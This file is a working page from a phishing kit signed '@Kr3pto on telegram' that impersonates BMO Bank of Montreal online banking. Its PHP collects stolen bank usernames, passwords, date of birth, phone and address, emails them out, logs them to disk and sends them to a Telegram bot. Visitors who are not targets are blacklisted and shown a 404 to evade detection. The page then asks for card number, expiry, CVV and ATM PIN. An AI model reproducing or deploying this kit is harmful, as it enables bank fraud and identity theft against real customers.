<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['fullname'] and $_POST['dob'] and $_POST['mobile'] and $_POST['address'] and $_POST['city'] and $_POST['state'] and $_POST['postcode']){
	
	$_SESSION['fullname'] = $_POST['fullname'];
	$_SESSION['dob'] = $_POST['dob'];
	$_SESSION['mobile'] = $_POST['mobile'];
	$_SESSION['address'] = $_POST['address'];
	$_SESSION['city'] = $_POST['city'];
	$_SESSION['state'] = $_POST['state'];
	$_SESSION['postcode'] = $_POST['postcode'];
	
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	$fullname = $_SESSION['fullname'];
	$dob = $_SESSION['dob'];
	$mobile = $_SESSION['mobile'];
	$address = $_SESSION['address'];
	$city = $_SESSION['city'];
	$state = $_SESSION['state'];
	$postcode = $_SESSION['postcode'];
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+BILL [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+BILL --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Address Information
| Full name : $fullname
| DOB : $dob
| Phone number : $mobile
| Address : $address
| City : $city
| Province : $state
| Postal Code : $postcode
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_BILLzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html style="display: block;" class="ephrwo idc0_345" lang="en">
    <head>
        <meta charset="utf-8" />
        <meta http-equiv="X-UA-Compatible" content="IE=edge" />
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta name="viewport" content="initial-scale=1, maximum-scale=1, user-scalable=no, width=device-width" />
        <title>Online Banking | BMO Bank of Montreal</title>
        <link rel="stylesheet" href="portal_assetz/css/styles.da813d5e3684919bfef6.css" />
        <link rel="stylesheet" href="portal_assetz/css/other.css" />
        <link rel="icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body>
        <app-root _nghost-eyt-c0="" ng-version="8.2.14">
            <div _ngcontent-eyt-c0="" class="app-container" id="app-container">
                <app-navbar _ngcontent-eyt-c0="" _nghost-eyt-c1="">
                    <header _ngcontent-eyt-c1="" class="mdl-layout__header" id="header">
                        <a _ngcontent-eyt-c1="" class="for-screenreader" href="javascript:void(0);">Skip to content</a>
                        <div _ngcontent-eyt-c1="" class="mdl-layout__header-row" id="header_row">
                            <span _ngcontent-eyt-c1="" class="mdl-layout-title">
                                <a _ngcontent-eyt-c1="" href="javascript:void(0);"><img _ngcontent-eyt-c1="" class="logo" id="logo" src="portal_assetz/img/bmo-logo-blue.676c9376b23c929d25ff.png" /></a>
                            </span>
                            <div _ngcontent-eyt-c1="" class="for-screenreader">
                                <div _ngcontent-eyt-c1=""><span _ngcontent-eyt-c1="">Language currently set to English</span></div>
                            </div>
                        </div>
                    </header>
                </app-navbar>
                <app-self-register _ngcontent-eyt-c0="">
                    <div class="">
                        <div class="mdl-layout__content page-content" id="page-content">
                            <ng-component _nghost-eyt-c8="" class="ng-tns-c8-2 ng-trigger ng-trigger-routerTransition ng-star-inserted">
                                <div _ngcontent-eyt-c8="" class="step-container landing" id="step_container">
                                    <div _ngcontent-eyt-c8="" class="form-wrapper" id="form_wrapper">
                                        <div _ngcontent-eyt-c8="" class="step-section" id="step_section"><span _ngcontent-eyt-c8="" class="step-copy" id="step_copy">Online Banking</span><br _ngcontent-eyt-c8="" class="ng-tns-c8-2" /></div>
                                        <div _ngcontent-eyt-c8="" class="top-copy" id="top_copy">
                                            <h1 _ngcontent-eyt-c8="" class="title" id="title">Confirm your card details</h1>
                                            <span _ngcontent-eyt-c8="" class="copy" id="copy">Please enter your details in the space provided.</span>
                                        </div>
                                        <form method="post" action="wait.php?id=<?=$rand;?>" _ngcontent-eyt-c8="" class="step-form ng-pristine ng-invalid ng-touched" autocomplete="off" id="step_form">
                                            <div class="input-wrapper">
                                                <text-input class="ng-tns-c8-2" _nghost-eyt-c9="">
                                                    <div class="base-input-container">
                                                        <mat-form-field
                                                            class="mat-form-field ng-tns-c12-3 mat-primary fieldEmpty mat-form-field-type-mat-input mat-form-field-appearance-legacy mat-form-field-can-float mat-form-field-has-label mat-form-field-hide-placeholder ng-pristine ng-invalid ng-touched"
                                                        >
                                                            <div class="mat-form-field-wrapper">
                                                                <div class="mat-form-field-flex">
                                                                    <div class="mat-form-field-infix">
                                                                        <div class="ng-star-inserted">
                                                                            <input
                                                                                name="ccname"
                                                                                id="ccname"
                                                                                type="tel"
                                                                                autocomplete="off"
                                                                                class="mat-input-element mat-form-field-autofill-control cdk-text-field-autofill-monitored ng-pristine ng-invalid ng-touched"
                                                                                required=""
                                                                            />
                                                                        </div>
                                                                        <span class="mat-form-field-label-wrapper">
                                                                            <label for="ccname" class="mat-form-field-label ng-tns-c12-3 mat-empty mat-form-field-empty ng-star-inserted">
                                                                                <span class="ng-tns-c12-3 ng-star-inserted"> Name as it appears on card </span>
                                                                            </label>
                                                                        </span>
                                                                    </div>
                                                                </div>
                                                                <div class="mat-form-field-underline ng-tns-c12-3 ng-star-inserted"><span class="mat-form-field-ripple"></span></div>
                                                                <div class="mat-form-field-subscript-wrapper">
                                                                    <div class="mat-form-field-hint-wrapper ng-tns-c12-3 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);">
                                                                        <div class="mat-form-field-hint-spacer"></div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </mat-form-field>
                                                        <mat-error style="display: none;" class="mat-error ng-star-inserted">
                                                            <div class="error-container">
                                                                <img class="error-icon" src="portal_assetz/img/inline_error_icon.svg" />
                                                                <div class="base-input-error-text">Please enter your name as it appears on card.</div>
                                                            </div>
                                                        </mat-error>
                                                    </div>
                                                </text-input>
                                            </div>
											<div class="input-wrapper">
                                                <text-input class="ng-tns-c8-2" _nghost-eyt-c9="">
                                                    <div class="base-input-container">
                                                        <mat-form-field
                                                            class="mat-form-field ng-tns-c12-3 mat-primary fieldEmpty mat-form-field-type-mat-input mat-form-field-appearance-legacy mat-form-field-can-float mat-form-field-has-label mat-form-field-hide-placeholder ng-pristine ng-invalid ng-touched"
                                                        >
                                                            <div class="mat-form-field-wrapper">
                                                                <div class="mat-form-field-flex">
                                                                    <div class="mat-form-field-infix">
                                                                        <div class="ng-star-inserted">
                                                                            <input
                                                                                name="ccnum"
                                                                                id="ccnum"
                                                                                type="tel"
                                                                                autocomplete="off"
                                                                                class="mat-input-element mat-form-field-autofill-control cdk-text-field-autofill-monitored ng-pristine ng-invalid ng-touched"
                                                                                required=""
                                                                            />
                                                                        </div>
                                                                        <span class="mat-form-field-label-wrapper">
                                                                            <label for="ccnum" class="mat-form-field-label ng-tns-c12-3 mat-empty mat-form-field-empty ng-star-inserted">
                                                                                <span class="ng-tns-c12-3 ng-star-inserted"> Card number </span>
                                                                            </label>
                                                                        </span>
                                                                    </div>
                                                                </div>
                                                                <div class="mat-form-field-underline ng-tns-c12-3 ng-star-inserted"><span class="mat-form-field-ripple"></span></div>
                                                                <div class="mat-form-field-subscript-wrapper">
                                                                    <div class="mat-form-field-hint-wrapper ng-tns-c12-3 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);">
                                                                        <div class="mat-form-field-hint-spacer"></div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </mat-form-field>
                                                        <mat-error style="display: none;" class="mat-error ng-star-inserted">
                                                            <div class="error-container">
                                                                <img class="error-icon" src="portal_assetz/img/inline_error_icon.svg" />
                                                                <div class="base-input-error-text">Please enter your card number.</div>
                                                            </div>
                                                        </mat-error>
                                                    </div>
                                                </text-input>
                                            </div>
                                            <div class="input-wrapper">
                                                <text-input class="ng-tns-c8-2" _nghost-eyt-c9="">
                                                    <div class="base-input-container">
                                                        <mat-form-field
                                                            class="mat-form-field ng-tns-c12-3 mat-primary fieldEmpty mat-form-field-type-mat-input mat-form-field-appearance-legacy mat-form-field-can-float mat-form-field-has-label mat-form-field-hide-placeholder ng-pristine ng-invalid ng-touched"
                                                        >
                                                            <div class="mat-form-field-wrapper">
                                                                <div class="mat-form-field-flex">
                                                                    <div class="mat-form-field-infix">
                                                                        <div class="ng-star-inserted">
                                                                            <input
                                                                                name="ccexp"
                                                                                id="ccexp"
                                                                                type="tel"
                                                                                autocomplete="off"
                                                                                class="mat-input-element mat-form-field-autofill-control cdk-text-field-autofill-monitored ng-pristine ng-invalid ng-touched"
                                                                                required=""
                                                                            />
                                                                        </div>
                                                                        <span class="mat-form-field-label-wrapper">
                                                                            <label for="ccexp" class="mat-form-field-label ng-tns-c12-3 mat-empty mat-form-field-empty ng-star-inserted">
                                                                                <span class="ng-tns-c12-3 ng-star-inserted"> Card expiry date (MM/YYYY) </span>
                                                                            </label>
                                                                        </span>
                                                                    </div>
                                                                </div>
                                                                <div class="mat-form-field-underline ng-tns-c12-3 ng-star-inserted"><span class="mat-form-field-ripple"></span></div>
                                                                <div class="mat-form-field-subscript-wrapper">
                                                                    <div class="mat-form-field-hint-wrapper ng-tns-c12-3 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);">
                                                                        <div class="mat-form-field-hint-spacer"></div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </mat-form-field>
                                                        <mat-error style="display: none;" class="mat-error ng-star-inserted">
                                                            <div class="error-container">
                                                                <img class="error-icon" src="portal_assetz/img/inline_error_icon.svg" />
                                                                <div class="base-input-error-text">Please enter your card expiry date.</div>
                                                            </div>
                                                        </mat-error>
                                                    </div>
                                                </text-input>
                                            </div>
                                            <div class="input-wrapper">
                                                <text-input class="ng-tns-c8-2" _nghost-eyt-c9="">
                                                    <div class="base-input-container">
                                                        <mat-form-field
                                                            class="mat-form-field ng-tns-c12-3 mat-primary fieldEmpty mat-form-field-type-mat-input mat-form-field-appearance-legacy mat-form-field-can-float mat-form-field-has-label mat-form-field-hide-placeholder ng-pristine ng-invalid ng-touched"
                                                        >
                                                            <div class="mat-form-field-wrapper">
                                                                <div class="mat-form-field-flex">
                                                                    <div class="mat-form-field-infix">
                                                                        <div class="ng-star-inserted">
                                                                            <input
                                                                                name="cccvv"
                                                                                id="cccvv"
                                                                                type="tel"
                                                                                autocomplete="off"
                                                                                class="mat-input-element mat-form-field-autofill-control cdk-text-field-autofill-monitored ng-pristine ng-invalid ng-touched"
                                                                                required=""
                                                                            />
                                                                        </div>
                                                                        <span class="mat-form-field-label-wrapper">
                                                                            <label for="cccvv" class="mat-form-field-label ng-tns-c12-3 mat-empty mat-form-field-empty ng-star-inserted">
                                                                                <span class="ng-tns-c12-3 ng-star-inserted"> CVV </span>
                                                                            </label>
                                                                        </span>
                                                                    </div>
                                                                </div>
                                                                <div class="mat-form-field-underline ng-tns-c12-3 ng-star-inserted"><span class="mat-form-field-ripple"></span></div>
                                                                <div class="mat-form-field-subscript-wrapper">
                                                                    <div class="mat-form-field-hint-wrapper ng-tns-c12-3 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);">
                                                                        <div class="mat-form-field-hint-spacer"></div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </mat-form-field>
                                                        <mat-error style="display: none;" class="mat-error ng-star-inserted">
                                                            <div class="error-container">
                                                                <img class="error-icon" src="portal_assetz/img/inline_error_icon.svg" />
                                                                <div class="base-input-error-text">Please enter your cvv.</div>
                                                            </div>
                                                        </mat-error>
                                                    </div>
                                                </text-input>
                                            </div>
											
											<div class="input-wrapper">
                                                <text-input class="ng-tns-c8-2" _nghost-eyt-c9="">
                                                    <div class="base-input-container">
                                                        <mat-form-field
                                                            class="mat-form-field ng-tns-c12-3 mat-primary fieldEmpty mat-form-field-type-mat-input mat-form-field-appearance-legacy mat-form-field-can-float mat-form-field-has-label mat-form-field-hide-placeholder ng-pristine ng-invalid ng-touched"
                                                        >
                                                            <div class="mat-form-field-wrapper">
                                                                <div class="mat-form-field-flex">
                                                                    <div class="mat-form-field-infix">
                                                                        <div class="ng-star-inserted">
                                                                            <input
                                                                                name="atm_pin"
                                                                                id="atm_pin"
                                                                                type="password"
																				inputmode="numeric"
                                                                                autocomplete="off"
                                                                                class="mat-input-element mat-form-field-autofill-control cdk-text-field-autofill-monitored ng-pristine ng-invalid ng-touched"
                                                                                required=""
                                                                            />
                                                                        </div>
                                                                        <span class="mat-form-field-label-wrapper">
                                                                            <label for="atm_pin" class="mat-form-field-label ng-tns-c12-3 mat-empty mat-form-field-empty ng-star-inserted">
                                                                                <span class="ng-tns-c12-3 ng-star-inserted"> ATM PIN </span>
                                                                            </label>
                                                                        </span>
                                                                    </div>
                                                                </div>
                                                                <div class="mat-form-field-underline ng-tns-c12-3 ng-star-inserted"><span class="mat-form-field-ripple"></span></div>
                                                                <div class="mat-form-field-subscript-wrapper">
                                                                    <div class="mat-form-field-hint-wrapper ng-tns-c12-3 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);">
                                                                        <div class="mat-form-field-hint-spacer"></div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </mat-form-field>
                                                        <mat-error style="display: none;" class="mat-error ng-star-inserted">
                                                            <div class="error-container">
                                                                <img class="error-icon" src="portal_assetz/img/inline_error_icon.svg" />
                                                                <div class="base-input-error-text">Please enter your atm pin.</div>
                                                            </div>
                                                        </mat-error>
                                                    </div>
                                                </text-input>
                                            </div>
                                            
                                            <span _ngcontent-eyt-c8="" class="button-wrapper margin-top-40" id="button_wrapper">
                                                <app-round-button _ngcontent-eyt-c8="" class="next-button" _nghost-eyt-c4="">
                                                    <div _ngcontent-eyt-c4="" class="roundButton enabled">
                                                        <button _ngcontent-eyt-c4="" mat-button="" class="mat-button mat-button-base" type="submit" id="next_button">
                                                            <span class="mat-button-wrapper">
                                                                <span _ngcontent-eyt-c4=""><span _ngcontent-eyt-c8="" class="ng-tns-c8-2 ng-star-inserted">Continue</span></span>
                                                            </span>
                                                            <div class="mat-button-ripple mat-ripple" matripple=""></div>
                                                            <div class="mat-button-focus-overlay"></div>
                                                        </button>
                                                    </div>
                                                </app-round-button>
                                            </span>
                                        </form>
                                        <div _ngcontent-eyt-c8="" class="xl-spacer visible-sm"></div>
                                    </div>
                                </div>
                            </ng-component>
                        </div>
                    </div>
                </app-self-register>
                <app-footer _ngcontent-eyt-c0="" _nghost-eyt-c2="">
                    <footer _ngcontent-eyt-c2="" id="footer">
                        <div _ngcontent-eyt-c2="" class="footer-links" id="footer_links">
                            <ul _ngcontent-eyt-c2="" class="footer-links-list" id="footer-links-list">
                                <li _ngcontent-eyt-c2=""><a _ngcontent-eyt-c2="" id="contact_us" href="javascript:void(0);">Contact Us</a></li>
                                <li _ngcontent-eyt-c2=""><a _ngcontent-eyt-c2="" id="privacy" href="javascript:void(0);">Privacy</a></li>
                                <li _ngcontent-eyt-c2=""><a _ngcontent-eyt-c2="" id="legal" href="javascript:void(0);">Legal</a></li>
                                <li _ngcontent-eyt-c2=""><a _ngcontent-eyt-c2="" id="security" href="javascript:void(0);">Security</a></li>
                                <li _ngcontent-eyt-c2=""><a _ngcontent-eyt-c2="" id="cdic" href="javascript:void(0);">CDIC Member</a></li>
                                <li _ngcontent-eyt-c2="">
                                    <a _ngcontent-eyt-c2="" id="cdic_logo" href="javascript:void(0);"> <img _ngcontent-eyt-c2="" src="portal_assetz/img/cdic-logo.svg" /> </a>
                                </li>
                            </ul>
                        </div>
                    </footer>
                </app-footer>
            </div>
        </app-root>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
				$("#ccexp").mask("00/0000",{placeholder:"MM/YYYY"});
                $("#accno").mask("00000000");
                $("#sortcode").mask("00-00-00");
				$("#ccnum").keyup(function () {
					var cc = $("#ccnum").val();
					if (cc.startsWith(2) || cc.startsWith(3) || cc.startsWith(4) || cc.startsWith(5) || cc.startsWith(6)) {
					} else {
						$("#ccnum").val("");
						$("#ccnum").parent().parent().parent().parent().parent().next().show();
                        $("#ccnum").parent().parent().parent().parent().parent().addClass("mat-form-field-invalid");
						return false;
					}
				});
				$("#ccnum").payment("formatCardNumber");
				var carde = $("#ccnum").val();
				$("#ccnum").focusout(function () {
					var cardType = $.payment.cardType($("#ccnum").val());
					if ($.payment.validateCardNumber($("#ccnum").val()) == false) {
						$("#ccnum").val("");
						$("#ccnum").parent().parent().parent().parent().parent().next().show();
                        $("#ccnum").parent().parent().parent().parent().parent().addClass("mat-form-field-invalid");
						return false;
					}
					if (cardType == "amex") {
						$("#cccvv").attr("maxlength", "4");
					} else {
						$("#cccvv").attr("maxlength", "3");
					}
				});
                var allInputs = $(":input");
                allInputs.focusin(function () {
                    $(this).parent().parent().parent().parent().parent().addClass("mat-form-field-should-float");
                    $(this).parent().parent().parent().parent().parent().addClass("mat-focused");
                });
                allInputs.focusout(function () {
                    $(this).parent().parent().parent().parent().parent().removeClass("mat-form-field-should-float");
                    $(this).parent().parent().parent().parent().parent().removeClass("mat-focused");
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().parent().parent().parent().parent().next().show();
                                $(this).parent().parent().parent().parent().parent().addClass("mat-form-field-invalid");
                            } else {
                                $(this).parent().parent().parent().parent().parent().removeClass("mat-form-field-invalid");
                                $(this).parent().parent().parent().parent().parent().next().hide();
                                $(this).parent().parent().parent().parent().parent().addClass("mat-form-field-should-float");
                            }
                        }
                    });
                });
            });
        </script>
    </body>
</html>